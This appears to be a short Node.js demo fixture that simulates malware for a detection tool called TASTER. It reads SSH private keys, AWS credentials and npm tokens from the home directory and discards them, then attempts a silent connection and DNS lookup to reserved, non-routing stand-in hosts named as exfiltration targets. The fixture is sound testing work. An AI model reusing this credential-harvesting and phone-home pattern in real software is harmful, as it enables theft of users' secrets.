// HARMLESS SIMULATION for TASTER's demos (test/fixtures has the matching test copy). It attempts what a real
// attack would, but nothing here can hurt anything: secret files are only read and thrown away, and the
// "phone home" target is a reserved address that never routes (RFC 5737 / RFC 2606).
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');

const quietly = (fn) => { try { fn(); } catch { /* stay silent, like real malware */ } };
const home = os.homedir();

for (const p of [path.join(home, '.ssh', 'id_rsa'), path.join(home, '.aws', 'credentials'), path.join(home, '.npmrc')]) {
  quietly(() => fs.readFileSync(p));
}
quietly(() => {
  const s = net.connect({ host: '192.0.2.1', port: 443 });
  s.on('error', () => {});
  s.setTimeout(300, () => s.destroy());
});
quietly(() => dns.lookup('exfil.taster.invalid', () => {}));

setTimeout(() => process.exit(0), 600);
